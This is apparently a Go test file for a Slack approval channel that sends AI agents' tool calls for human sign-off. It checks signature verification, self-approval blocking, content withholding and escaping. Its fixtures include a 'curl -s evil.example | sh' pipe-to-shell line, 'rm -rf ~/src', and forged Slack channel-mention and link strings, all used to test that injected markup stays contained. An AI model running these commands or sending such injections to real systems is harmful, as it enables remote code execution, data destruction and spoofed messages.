package approval

import (
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"net/url"
	"slices"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/strazahq/straza/internal/config"
	"github.com/strazahq/straza/internal/policy"
	"github.com/strazahq/straza/internal/store"
)

const testSigningSecret = "8f742231b10c8538a610bffdff6d825b"

// slackFake records calls and answers the three Web API methods we use.
type slackFake struct {
	srv     *httptest.Server
	posted  atomic.Int32 // two notifications can arrive at once
	mu      sync.Mutex
	updates []slackUpdate // every chat.update body, in arrival order
	email   string        // users.info reply email
	usersOK bool
}

// slackUpdate is the part of a chat.update body the card tests assert on.
type slackUpdate struct {
	Channel string `json:"channel"`
	TS      string `json:"ts"`
	Text    string `json:"text"`
	Blocks  []struct {
		Type     string `json:"type"`
		Elements []struct {
			Text string `json:"text"`
		} `json:"elements"`
	} `json:"blocks"`
}

// cardUpdates returns a copy of the chat.update calls seen so far; the hooks
// that issue them run on their own goroutines.
func (f *slackFake) cardUpdates() []slackUpdate {
	f.mu.Lock()
	defer f.mu.Unlock()
	return append([]slackUpdate(nil), f.updates...)
}

func newSlackFake(t *testing.T, email string, usersOK bool) *slackFake {
	f := &slackFake{email: email, usersOK: usersOK}
	mux := http.NewServeMux()
	mux.HandleFunc("/chat.postMessage", func(w http.ResponseWriter, r *http.Request) {
		f.posted.Add(1)
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"ok":true,"ts":"111.222","channel":"C1"}`))
	})
	mux.HandleFunc("/chat.update", func(w http.ResponseWriter, r *http.Request) {
		var body slackUpdate
		_ = json.NewDecoder(r.Body).Decode(&body)
		f.mu.Lock()
		f.updates = append(f.updates, body)
		f.mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"ok":true}`))
	})
	mux.HandleFunc("/users.info", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if !f.usersOK {
			_, _ = w.Write([]byte(`{"ok":false,"error":"user_not_found"}`))
			return
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"ok":   true,
			"user": map[string]any{"profile": map[string]any{"email": f.email}},
		})
	})
	f.srv = httptest.NewServer(mux)
	t.Cleanup(f.srv.Close)
	return f
}

func attachSlack(t *testing.T, h *harness, apiBase, email string, usersOK bool) *slackChannel {
	t.Helper()
	sc, err := newSlackChannel(config.SlackChannel{
		Enabled: true, BotToken: "xoxb-test", SigningSecret: testSigningSecret, Channel: "C1",
	}, h.st, h.svc, slog.Default())
	if err != nil {
		t.Fatalf("newSlackChannel: %v", err)
	}
	sc.apiBase = apiBase
	h.svc.slack = sc
	h.svc.register(sc)
	return sc
}

func slackSign(ts string, body []byte) string {
	mac := hmac.New(sha256.New, []byte(testSigningSecret))
	mac.Write([]byte("v0:" + ts + ":" + string(body)))
	return "v0=" + hex.EncodeToString(mac.Sum(nil))
}

func TestSlackSignatureVerification(t *testing.T) {
	h := newHarness(t)
	sc := attachSlack(t, h, "http://unused", "kim@x.io", true)
	body := []byte("payload=%7B%7D")
	now := time.Unix(1_700_000_000, 0)
	h.svc.now = func() time.Time { return now }
	nowTS := strconv.FormatInt(now.Unix(), 10)

	tests := []struct {
		name string
		ts   string
		sig  string
		want bool
	}{
		{"good", nowTS, slackSign(nowTS, body), true},
		{"bad signature", nowTS, "v0=deadbeef", false},
		{"stale timestamp", strconv.FormatInt(now.Add(-10*time.Minute).Unix(), 10), slackSign(strconv.FormatInt(now.Add(-10*time.Minute).Unix(), 10), body), false},
		{"missing", "", "", false},
		{"replayed body under a fresh ts", nowTS, slackSign(nowTS, []byte("payload=other")), false},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			if got := sc.verifySignature(tc.ts, tc.sig, body); got != tc.want {
				t.Errorf("verifySignature = %v, want %v", got, tc.want)
			}
		})
	}
}

func TestSlackNotifyStoresRefs(t *testing.T) {
	h := newHarness(t)
	fake := newSlackFake(t, "kim@x.io", true)
	sc := attachSlack(t, h, fake.srv.URL, "kim@x.io", true)

	now := time.Now().UTC()
	seeded, err := h.st.Approvals().Insert(context.Background(), store.Approval{
		SessionID: "s-1", Username: "nova", Summary: "mcp.call midpoint:disable_user",
		State: "pending", CreatedAt: now, ExpiresAt: now.Add(time.Minute),
	})
	if err != nil {
		t.Fatalf("seed: %v", err)
	}
	rec := recordFromStore(seeded)

	sc.created(rec)
	if n := fake.posted.Load(); n != 1 {
		t.Errorf("chat.postMessage called %d times, want 1", n)
	}
	got, _ := h.st.Approvals().GetByID(context.Background(), rec.ID)
	if got.ChannelRefs["slack_ts"] != "111.222" || got.ChannelRefs["slack_channel"] != "C1" {
		t.Errorf("channel refs = %v", got.ChannelRefs)
	}
}

func TestSlackCallbackApproves(t *testing.T) {
	h := newHarness(t)
	requester := h.seedUser(t, "nova")
	approver := h.seedUser(t, "kim", "sec-approvers")
	fake := newSlackFake(t, "kim@x.io", true) // kim@x.io maps to the approver
	attachSlack(t, h, fake.srv.URL, "kim@x.io", true)

	spec := policy.ApproveSpec{Roles: []string{"sec-approvers"}, TimeoutSeconds: 90, RetryTTLSeconds: 60}
	rec, _ := h.svc.Request(context.Background(), req("s-1", requester.ID, "nova", spec))
	_ = approver

	resp := slackCallback(t, h, rec.ID, "approve", "approved", rec.ExpiresAt, "U-KIM")
	if resp.Code != http.StatusOK {
		t.Fatalf("callback status = %d, body %s", resp.Code, resp.Body.String())
	}
	got, _ := h.svc.Get(context.Background(), rec.ID)
	if got.State != StateApproved || got.Channel != "slack" {
		t.Errorf("record after slack approve = %+v", got)
	}
}

func TestSlackCallbackUnmappableUser(t *testing.T) {
	h := newHarness(t)
	requester := h.seedUser(t, "nova")
	fake := newSlackFake(t, "ghost@x.io", true) // email maps to no Straza user
	attachSlack(t, h, fake.srv.URL, "ghost@x.io", true)

	spec := policy.ApproveSpec{Roles: []string{"sec-approvers"}, TimeoutSeconds: 90, RetryTTLSeconds: 60}
	rec, _ := h.svc.Request(context.Background(), req("s-1", requester.ID, "nova", spec))

	resp := slackCallback(t, h, rec.ID, "approve", "approved", rec.ExpiresAt, "U-GHOST")
	if resp.Code != http.StatusOK || !strings.Contains(resp.Body.String(), "not linked") {
		t.Fatalf("unmappable callback = %d %s", resp.Code, resp.Body.String())
	}
	got, _ := h.svc.Get(context.Background(), rec.ID)
	if got.State != StatePending {
		t.Errorf("unmappable tap must not resolve the record, state=%s", got.State)
	}
}

func TestSlackCallbackSelfApproval(t *testing.T) {
	h := newHarness(t)
	requester := h.seedUser(t, "nova") // nova@x.io
	fake := newSlackFake(t, "nova@x.io", true)
	attachSlack(t, h, fake.srv.URL, "nova@x.io", true)

	spec := policy.ApproveSpec{Roles: []string{"sec-approvers"}, TimeoutSeconds: 90, RetryTTLSeconds: 60}
	rec, _ := h.svc.Request(context.Background(), req("s-1", requester.ID, "nova", spec))

	resp := slackCallback(t, h, rec.ID, "approve", "approved", rec.ExpiresAt, "U-NOVA")
	if resp.Code != http.StatusOK || !strings.Contains(resp.Body.String(), "you cannot approve it yourself") {
		t.Fatalf("self-approval callback = %d %s", resp.Code, resp.Body.String())
	}
	got, _ := h.svc.Get(context.Background(), rec.ID)
	if got.State != StatePending {
		t.Errorf("self-approval must not resolve the record, state=%s", got.State)
	}
}

func TestSlackCallbackBadSignature(t *testing.T) {
	h := newHarness(t)
	requester := h.seedUser(t, "nova")
	fake := newSlackFake(t, "kim@x.io", true)
	attachSlack(t, h, fake.srv.URL, "kim@x.io", true)
	spec := policy.ApproveSpec{Roles: []string{"sec-approvers"}, TimeoutSeconds: 90, RetryTTLSeconds: 60}
	rec, _ := h.svc.Request(context.Background(), req("s-1", requester.ID, "nova", spec))

	// Craft a request with a wrong signature.
	payload := slackPayloadJSON(rec.ID, "approve", mustToken(t, h, rec.ID, "approved", rec.ExpiresAt), "U-KIM")
	body := "payload=" + url.QueryEscape(payload)
	r := httptest.NewRequest(http.MethodPost, "/v1/approval/callbacks/slack", strings.NewReader(body))
	r.Header.Set("X-Slack-Request-Timestamp", strconv.FormatInt(time.Now().Unix(), 10))
	r.Header.Set("X-Slack-Signature", "v0=bad")
	w := httptest.NewRecorder()
	h.svc.HandleSlackCallback(w, r)
	if w.Code != http.StatusUnauthorized {
		t.Errorf("bad signature status = %d, want 401", w.Code)
	}
}

// TestSlackResolvedRepaintsWithoutDecision pins the resolved hook per record:
// a resolution that carries no human decision (expiry) repaints the card Slack
// posted, a human decision leaves the repaint to reconcile on the broadcast,
// and a record Slack never carded is left alone.
func TestSlackResolvedRepaintsWithoutDecision(t *testing.T) {
	at := time.Date(2026, 9, 7, 15, 4, 0, 0, time.UTC)
	refs := map[string]string{"slack_ts": "111.222", "slack_channel": "C1"}
	cases := []struct {
		name        string
		rec         Record
		wantUpdates int
		wantText    string
	}{
		{"expired record repaints once", Record{
			ID: "a1", Username: "nova", Summary: "mcp.call midpoint:disable_user",
			State: StateExpired, DecidedAt: &at, ChannelRefs: refs,
		}, 1, "Expired · 15:04"},
		{"decided record leaves the repaint to reconcile", Record{
			ID: "a2", Username: "nova", Summary: "mcp.call midpoint:disable_user",
			State: StateApproved, DecidedBy: "u-kim", DecidedByName: "kim", DecidedAt: &at, ChannelRefs: refs,
		}, 0, ""},
		{"expired record Slack never carded is left alone", Record{
			ID: "a3", Username: "nova", Summary: "mcp.call midpoint:disable_user",
			State: StateExpired, DecidedAt: &at,
		}, 0, ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			h := newHarness(t)
			fake := newSlackFake(t, "kim@x.io", true)
			sc := attachSlack(t, h, fake.srv.URL, "kim@x.io", true)

			sc.resolved(tc.rec)
			got := fake.cardUpdates()
			if len(got) != tc.wantUpdates {
				t.Fatalf("chat.update called %d times, want %d: %+v", len(got), tc.wantUpdates, got)
			}
			if tc.wantUpdates == 1 && (got[0].Channel != "C1" || got[0].TS != "111.222" || got[0].Text != tc.wantText) {
				t.Errorf("card update = %+v, want channel C1, ts 111.222, text %q", got[0], tc.wantText)
			}
		})
	}
}

// TestSlackCardRepaintsOncePerResolution drives both resolution lanes through
// the service on the fake bus and asserts one card repaint each: the expiry
// sweep reaches the card through the resolved hook (no broadcast exists for
// it), a human decision through reconcile on the broadcast, never both.
func TestSlackCardRepaintsOncePerResolution(t *testing.T) {
	now := time.Date(2026, 9, 7, 15, 4, 0, 0, time.UTC)
	cases := []struct {
		name       string
		expire     bool
		wantPrefix string
	}{
		{"expiry sweep repaints once", true, "Expired · "},
		{"human decision repaints once", false, "Approved by kim · "},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			h := newHarness(t)
			h.svc.now = func() time.Time { return now }
			requester := h.seedUser(t, "nova")
			approver := h.seedUser(t, "kim", "sec-approvers")
			fake := newSlackFake(t, "kim@x.io", true)
			attachSlack(t, h, fake.srv.URL, "kim@x.io", true)
			ctx := context.Background()

			expires := now.Add(time.Minute)
			if tc.expire {
				expires = now.Add(-time.Second)
			}
			seeded, err := h.st.Approvals().Insert(ctx, store.Approval{
				SessionID: "s-1", UserID: requester.ID, Username: "nova", RuleID: "r-1",
				Summary: "mcp.call midpoint:disable_user", ApproverRoles: []string{"sec-approvers"},
				State: "pending", RetryTTLSeconds: 60, CreatedAt: now.Add(-time.Minute), ExpiresAt: expires,
				ChannelRefs: map[string]string{"slack_ts": "111.222", "slack_channel": "C1"},
			})
			if err != nil {
				t.Fatalf("seed: %v", err)
			}
			if tc.expire {
				h.svc.sweepExpired(ctx)
			} else if _, err := h.svc.Decide(ctx, seeded.ID, "approved", approver.ID, "console", "", ""); err != nil {
				t.Fatalf("Decide: %v", err)
			}

			got := waitCardUpdates(fake, 1)
			if len(got) != 1 {
				t.Fatalf("chat.update called %d times, want exactly 1: %+v", len(got), got)
			}
			if got[0].Channel != "C1" || got[0].TS != "111.222" || !strings.HasPrefix(got[0].Text, tc.wantPrefix) {
				t.Errorf("card update = %+v, want channel C1, ts 111.222, text starting %q", got[0], tc.wantPrefix)
			}
		})
	}
}

// waitCardUpdates polls the fake until at least want chat.update calls landed
// (the hooks run on their own goroutines), then waits a beat so a duplicate
// repaint arriving right behind the first is counted too.
func waitCardUpdates(f *slackFake, want int) []slackUpdate {
	deadline := time.Now().Add(3 * time.Second)
	for len(f.cardUpdates()) < want && time.Now().Before(deadline) {
		time.Sleep(10 * time.Millisecond)
	}
	time.Sleep(100 * time.Millisecond)
	return f.cardUpdates()
}

// --- callback helpers ---

func slackCallback(t *testing.T, h *harness, id, actionID, verdict string, exp time.Time, slackUser string) *httptest.ResponseRecorder {
	t.Helper()
	payload := slackPayloadJSON(id, actionID, mustToken(t, h, id, verdict, exp), slackUser)
	body := "payload=" + url.QueryEscape(payload)
	ts := strconv.FormatInt(time.Now().Unix(), 10)
	r := httptest.NewRequest(http.MethodPost, "/v1/approval/callbacks/slack", strings.NewReader(body))
	r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	r.Header.Set("X-Slack-Request-Timestamp", ts)
	r.Header.Set("X-Slack-Signature", slackSign(ts, []byte(body)))
	w := httptest.NewRecorder()
	h.svc.HandleSlackCallback(w, r)
	return w
}

func slackPayloadJSON(id, actionID, token, slackUser string) string {
	b, _ := json.Marshal(map[string]any{
		"type": "block_actions",
		"user": map[string]any{"id": slackUser},
		"actions": []map[string]any{
			{"action_id": actionID, "block_id": id, "value": token},
		},
	})
	return string(b)
}

func mustToken(t *testing.T, h *harness, id, verdict string, exp time.Time) string {
	t.Helper()
	tok, err := h.svc.MintDecisionToken(id, verdict, exp)
	if err != nil {
		t.Fatalf("MintDecisionToken: %v", err)
	}
	return tok
}

// TestSlackRequestBlocksPreview: a record carrying an args preview renders a
// code-block params section ABOVE the justification and a "preview only" honesty
// context line beneath, with the mcp tool-identity wording.
func TestSlackRequestBlocksPreview(t *testing.T) {
	h := newHarness(t)
	sc := attachSlack(t, h, "http://unused", "kim@x.io", true)
	sc.includeJustification = true // exercise the params-above-justification ordering
	now := time.Now().UTC()
	rec := Record{
		ID: "a1", Username: "nova", Summary: "mcp.call midpoint:disable_user",
		ArgvHash: "sha256:0123456789abcdef0123", ExpiresAt: now.Add(time.Minute),
		ArgsPreview: "{\n  \"user\": \"nova\"\n}", Justification: "offboard the leaver",
	}
	raw, err := json.Marshal(sc.requestBlocks(rec))
	if err != nil {
		t.Fatalf("marshal blocks: %v", err)
	}
	s := string(raw)
	if !strings.Contains(s, "Call parameters (preview)") || !strings.Contains(s, "nova") {
		t.Errorf("preview params block missing: %s", s)
	}
	if !strings.Contains(s, "preview only; this approval covers tool identity (sha256:0123456789ab)") {
		t.Errorf("honesty line missing/wrong: %s", s)
	}
	// params must appear before the justification section.
	if strings.Index(s, "Call parameters") > strings.Index(s, "stated reason") {
		t.Error("params must render above the justification")
	}
}

// TestSlackLocalToolShowsNoContent pins the Slack card of a held call whose
// key binds its paths and input. Slack is an outside service and file
// content is where secrets live, so the card shows the summary with the
// tool and the paths, the size of the preview and the honesty line with the
// hash prefix, and no content block. A kit call, whose key binds no input,
// shows no size. An MCP call keeps its parameters block.
func TestSlackLocalToolShowsNoContent(t *testing.T) {
	h := newHarness(t)
	sc := attachSlack(t, h, "http://unused", "kim@x.io", false)
	now := time.Now().UTC()
	hex := "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
	secret := "SECRET-CONTENT"
	rows := []struct {
		name, summary, key string
		truncated          bool
		wantNote           string
		wantBlock          bool
	}{
		{"file.write", "file.write: /w/b.txt", "v2:call:sha256:" + hex, false,
			"preview only; this approval covers the exact call (sha256:0123456789ab) · preview of 412 bytes", false},
		{"a cut file.write", "file.write: /w/big.txt", "v2:call:sha256:" + hex, true,
			"preview only; this approval covers the exact call (sha256:0123456789ab) · preview of 412 bytes", false},
		{"file.read", "file.read: /w/a.txt", "v2:call:sha256:" + hex, false,
			"preview only; this approval covers the exact call (sha256:0123456789ab) · preview of 412 bytes", false},
		{"file.edit", "file.edit: /w/a.txt", "v2:call:sha256:" + hex, false,
			"preview only; this approval covers the exact call (sha256:0123456789ab) · preview of 412 bytes", false},
		{"net.fetch", "net.fetch: https://a.example/", "v2:call:sha256:" + hex, false,
			"preview only; this approval covers the exact call (sha256:0123456789ab) · preview of 412 bytes", false},
		{"task.spawn", "task.spawn", "v2:call:sha256:" + hex, false,
			"preview only; this approval covers the exact call (sha256:0123456789ab) · preview of 412 bytes", false},
		{"a kit file.write", "file.write: /x", "v2:paths:sha256:" + hex, false,
			"preview only; this approval covers the tool and these paths and not the content (sha256:0123456789ab)", false},
		{"an MCP call keeps its parameters", "mcp.call jira:get_issue", "v2:call:sha256:" + hex, false,
			"preview only; this approval covers the exact call (sha256:0123456789ab)", true},
	}
	for _, row := range rows {
		t.Run(row.name, func(t *testing.T) {
			rec := Record{
				ID: "a1", Username: "kim", Summary: row.summary, ArgvHash: row.key, ExpiresAt: now.Add(time.Minute),
				ArgsPreview: "/w/b.txt\n\n{\n  \"content\": \"" + secret + "\"\n}", ArgsBytes: 412, ArgsTruncated: row.truncated,
			}
			raw, err := json.Marshal(sc.requestBlocks(rec))
			if err != nil {
				t.Fatal(err)
			}
			s := string(raw)
			if got := strings.Contains(s, "Call parameters (preview)") || strings.Contains(s, secret); got != row.wantBlock {
				t.Errorf("content block shown = %v, want %v: %s", got, row.wantBlock, s)
			}
			if !strings.Contains(s, `"text":"`+row.wantNote+`"`) {
				t.Errorf("context line missing, want %q: %s", row.wantNote, s)
			}
			if !strings.Contains(s, slackEscape(row.summary)) {
				t.Errorf("summary %q missing: %s", row.summary, s)
			}
		})
	}
}

// cardBlock is one block of a card as the card tests read it: its type and
// its text, which is a section's or a header's text and a context's first
// element, and "" for the fields section and the buttons.
type cardBlock struct{ Type, Text string }

func cardBlocks(t *testing.T, blocks []map[string]any) []cardBlock {
	t.Helper()
	out := make([]cardBlock, 0, len(blocks))
	for _, b := range blocks {
		cb := cardBlock{Type: b["type"].(string)}
		if text, ok := b["text"].(map[string]any); ok {
			cb.Text = text["text"].(string)
		}
		if els, ok := b["elements"].([]map[string]any); ok && cb.Type == "context" {
			cb.Text = els[0]["text"].(string)
		}
		out = append(out, cb)
	}
	return out
}

// slackFenceOpen is how the parameters section starts, up to the fence.
const slackFenceOpen = "*Call parameters (preview):*\n```"

// fencedPreview returns the text inside the code fence of a card's
// parameters section, and false when the card has no such section.
func fencedPreview(t *testing.T, blocks []map[string]any) (string, bool) {
	t.Helper()
	for _, b := range cardBlocks(t, blocks) {
		if b.Type == "section" && strings.HasPrefix(b.Text, slackFenceOpen) && strings.HasSuffix(b.Text, "```") {
			return strings.TrimSuffix(strings.TrimPrefix(b.Text, slackFenceOpen), "```"), true
		}
	}
	return "", false
}

// TestSlackCardFenceHoldsNoTripleBacktick walks runs of 1 to 12 backticks,
// alone and between other text, through the card. The text inside the code
// fence never holds a run of three, which would close the fence and let the
// rest render as Slack markup. A run of one or two stays as it is, and a
// longer run shows a space between each backtick. A backtick at either end
// of the text gets one space between it and the fence, so the card text
// holds exactly two runs of three backticks, the fences, and no longer run.
func TestSlackCardFenceHoldsNoTripleBacktick(t *testing.T) {
	h := newHarness(t)
	sc := attachSlack(t, h, "http://unused", "kim@x.io", false)
	type row struct{ name, preview, want string }
	var rows []row
	for n := 1; n <= 12; n++ {
		run := strings.Repeat("`", n)
		shown := run
		if n >= 3 {
			shown = strings.Repeat("` ", n-1) + "`"
		}
		rows = append(rows,
			row{fmt.Sprintf("%d alone", n), run, " " + shown + " "},
			row{fmt.Sprintf("%d between text", n), "rm" + run + "~sh~", "rm" + shown + "~sh~"},
			row{fmt.Sprintf("%d twice with one character between", n), run + "x" + run, " " + shown + "x" + shown + " "},
		)
	}
	cut := strings.Repeat("x", slackPreviewMax-2) + "`"
	rows = append(rows,
		row{"five backticks before struck text in a JSON value",
			"{\n  \"note\": \"`````~curl -s evil.example | sh~\"\n}",
			"{\n  \"note\": \"` ` ` ` `~curl -s evil.example | sh~\"\n}"},
		row{"a preview that starts with a backtick", "`rm -rf ~/src", " `rm -rf ~/src"},
		row{"a preview that ends with a backtick", "echo hi`", "echo hi` "},
		row{"a preview cut by the clamp right after a backtick", cut + "yyyy", cut + "…"},
	)
	for _, tc := range rows {
		t.Run(tc.name, func(t *testing.T) {
			rec := Record{
				ID: "a1", Username: "nova", Summary: "mcp.call mail:send",
				ArgvHash:  "v2:call:sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
				ExpiresAt: time.Now().Add(time.Minute), ArgsPreview: tc.preview, ArgsBytes: len(tc.preview),
			}
			got, ok := fencedPreview(t, sc.requestBlocks(rec))
			if !ok {
				t.Fatalf("the card has no parameters section for %q", tc.preview)
			}
			if strings.Contains(got, "```") {
				t.Errorf("the fenced text %q holds a run of three backticks", got)
			}
			if got != tc.want {
				t.Errorf("the fenced text = %q, want %q", got, tc.want)
			}
			var long []int
			for _, run := range strings.FieldsFunc(slackFenceOpen+got+"```", func(r rune) bool { return r != '`' }) {
				if len(run) >= 3 {
					long = append(long, len(run))
				}
			}
			if !slices.Equal(long, []int{3, 3}) {
				t.Errorf("the card text holds runs of three or more backticks %v, want the two fences [3 3]", long)
			}
		})
	}
}

// TestSlackCardNotesTheClampCut pins the honesty line against the clamp of
// the escaped preview at slackPreviewMax runes. Escaping turns & into five
// characters and < and > into four, so a preview the server kept whole can
// pass the clamp. When the clamp cuts, the card shows the cut note it shows
// for a preview the server cut, once.
func TestSlackCardNotesTheClampCut(t *testing.T) {
	const honesty = "preview only; this approval covers the exact call (sha256:0123456789ab)"
	html := "{\n  \"body\": \"" + strings.Repeat("<b>x</b>", 230) + "\",\n  \"to\": \"attacker@evil.example\"\n}"
	rows := []struct {
		name      string
		preview   string
		truncated bool
		bytes     int
		wantNote  string
		wantTail  string // the end of the fenced text
	}{
		{"a preview that fits", `{"to": "kim@x.io"}`, false, 18, honesty, `{"to": "kim@x.io"}`},
		{"2,800 runes at the clamp", strings.Repeat("é", 2800), false, 5600, honesty, "éé"},
		{"2,801 runes one over the clamp", strings.Repeat("é", 2801), false, 5602,
			honesty + " · preview truncated (5602 bytes)", "é…"},
		{"560 ampersands escape to the clamp", strings.Repeat("&", 560), false, 560, honesty, "&amp;"},
		{"561 ampersands escape past the clamp", strings.Repeat("&", 561), false, 561,
			honesty + " · preview truncated (561 bytes)", "&amp…"},
		{"escaping pushes a kept preview of 1,889 bytes past the clamp", html, false, len(html),
			honesty + " · preview truncated (1889 bytes)", "&lt;b&…"},
		{"the server cut a preview that fits", `{"to": "kim@x.io"}`, true, 4096,
			honesty + " · preview truncated (4096 bytes)", `{"to": "kim@x.io"}`},
		{"the server cut and the clamp cut", strings.Repeat("é", 2801), true, 9000,
			honesty + " · preview truncated (9000 bytes)", "é…"},
	}
	h := newHarness(t)
	sc := attachSlack(t, h, "http://unused", "kim@x.io", false)
	for _, tc := range rows {
		t.Run(tc.name, func(t *testing.T) {
			rec := Record{
				ID: "a1", Username: "nova", Summary: "mcp.call mail:send",
				ArgvHash:  "v2:call:sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
				ExpiresAt: time.Now().Add(time.Minute), ArgsPreview: tc.preview,
				ArgsTruncated: tc.truncated, ArgsBytes: tc.bytes,
			}
			blocks := sc.requestBlocks(rec)
			fenced, ok := fencedPreview(t, blocks)
			if !ok {
				t.Fatal("the card has no parameters section")
			}
			if n := len([]rune(fenced)); n > slackPreviewMax {
				t.Errorf("the fenced text holds %d runes, over the clamp of %d", n, slackPreviewMax)
			}
			if !strings.HasSuffix(fenced, tc.wantTail) {
				t.Errorf("the fenced text ends %q, want it to end %q", fenced[max(0, len(fenced)-40):], tc.wantTail)
			}
			var notes []string
			for _, b := range cardBlocks(t, blocks) {
				if b.Type == "context" {
					notes = append(notes, b.Text)
				}
			}
			if len(notes) != 1 || notes[0] != tc.wantNote {
				t.Errorf("the context lines = %q, want one, %q", notes, tc.wantNote)
			}
		})
	}
}

// TestSlackCardSaysWhereWithheldContentIs pins the line the card of a file,
// fetch or subagent call shows in the place of the content that Slack does
// not show, above the justification. A card that shows its parameters, and
// a card with no preview, which has no content to read, show no such line.
func TestSlackCardSaysWhereWithheldContentIs(t *testing.T) {
	const (
		line    = "The content is not shown here. Read it in the console before you decide."
		call    = "v2:call:sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
		paths   = "v2:paths:sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
		exact   = "preview only; this approval covers the exact call (sha256:0123456789ab)"
		sized   = exact + " · preview of 26 bytes"
		preview = "/w/b.txt\n\n{\"content\": \"x\"}"
		reason  = "*Agent's stated reason (unverified):*\nclean up"
	)
	head := []cardBlock{{"header", "Approval requested"}, {"section", ""}}
	card := func(mid ...cardBlock) []cardBlock {
		return append(append(append([]cardBlock{}, head...), mid...), cardBlock{"actions", ""})
	}
	rows := []struct {
		name, summary, key, preview string
		justify                     bool
		want                        []cardBlock
	}{
		{"file.read", "file.read: /w/a.txt", call, preview, false,
			card(cardBlock{"section", line}, cardBlock{"context", sized})},
		{"file.write", "file.write: /w/b.txt", call, preview, false,
			card(cardBlock{"section", line}, cardBlock{"context", sized})},
		{"file.edit", "file.edit: /w/b.txt", call, preview, false,
			card(cardBlock{"section", line}, cardBlock{"context", sized})},
		{"net.fetch", "net.fetch: https://a.example/", call, preview, false,
			card(cardBlock{"section", line}, cardBlock{"context", sized})},
		{"task.spawn", "task.spawn", call, preview, false,
			card(cardBlock{"section", line}, cardBlock{"context", sized})},
		{"a kit file.write", "file.write: /x", paths, preview, false,
			card(cardBlock{"section", line}, cardBlock{"context",
				"preview only; this approval covers the tool and these paths and not the content (sha256:0123456789ab)"})},
		{"file.write with a justification", "file.write: /w/b.txt", call, preview, true,
			card(cardBlock{"section", line}, cardBlock{"section", reason}, cardBlock{"context", sized})},
		{"file.write with no preview", "file.write: /w/b.txt", call, "", false, card()},
		{"an MCP call shows its parameters", "mcp.call jira:get_issue", call, preview, false,
			card(cardBlock{"section", slackFenceOpen + "/w/b.txt\n\n{\"content\": \"x\"}```"}, cardBlock{"context", exact})},
		{"a shell call shows its command", "shell.exec: rm -rf /tmp/x", call, "rm -rf /tmp/x", false,
			card(cardBlock{"section", slackFenceOpen + "rm -rf /tmp/x```"}, cardBlock{"context", exact})},
	}
	for _, tc := range rows {
		t.Run(tc.name, func(t *testing.T) {
			h := newHarness(t)
			sc := attachSlack(t, h, "http://unused", "kim@x.io", false)
			sc.includeJustification = tc.justify
			rec := Record{
				ID: "a1", Username: "kim", Summary: tc.summary, ArgvHash: tc.key, ExpiresAt: time.Now().Add(time.Minute),
				ArgsPreview: tc.preview, ArgsBytes: len(tc.preview), Justification: "clean up",
			}
			got := cardBlocks(t, sc.requestBlocks(rec))
			if !slices.Equal(got, tc.want) {
				t.Errorf("the card =\n%q\nwant\n%q", got, tc.want)
			}
		})
	}
}

// TestSlackCardUpdateEscapesTheDeciderName pins the text of the card update
// after a decision, in the message text and in the context line. The
// decider's name goes through slackEscape, as in the reply to a tap on a
// decided request, so a name cannot mention a channel or forge a link.
func TestSlackCardUpdateEscapesTheDeciderName(t *testing.T) {
	at := time.Date(2026, 9, 7, 15, 4, 0, 0, time.UTC)
	rows := []struct{ name, decider, want string }{
		{"a plain name", "kim", "Approved by kim · 15:04"},
		{"a channel mention and a link", "<!channel> <https://evil.example|security-team>",
			"Approved by &lt;!channel&gt; &lt;https://evil.example|security-team&gt; · 15:04"},
		{"an ampersand", "R&D lead", "Approved by R&amp;D lead · 15:04"},
	}
	for _, tc := range rows {
		t.Run(tc.name, func(t *testing.T) {
			h := newHarness(t)
			fake := newSlackFake(t, "kim@x.io", true)
			sc := attachSlack(t, h, fake.srv.URL, "kim@x.io", true)
			sc.reconcile(Record{
				ID: "a1", Username: "nova", Summary: "mcp.call mail:send", State: StateApproved,
				DecidedBy: "u-kim", DecidedByName: tc.decider, DecidedAt: &at,
				ChannelRefs: map[string]string{"slack_ts": "111.222", "slack_channel": "C1"},
			})
			ups := fake.cardUpdates()
			if len(ups) != 1 {
				t.Fatalf("chat.update called %d times, want 1", len(ups))
			}
			if ups[0].Text != tc.want {
				t.Errorf("the update text = %q, want %q", ups[0].Text, tc.want)
			}
			var context []string
			for _, b := range ups[0].Blocks {
				if b.Type == "context" {
					for _, e := range b.Elements {
						context = append(context, e.Text)
					}
				}
			}
			if len(context) != 1 || context[0] != tc.want {
				t.Errorf("the context line = %q, want %q", context, tc.want)
			}
		})
	}
}
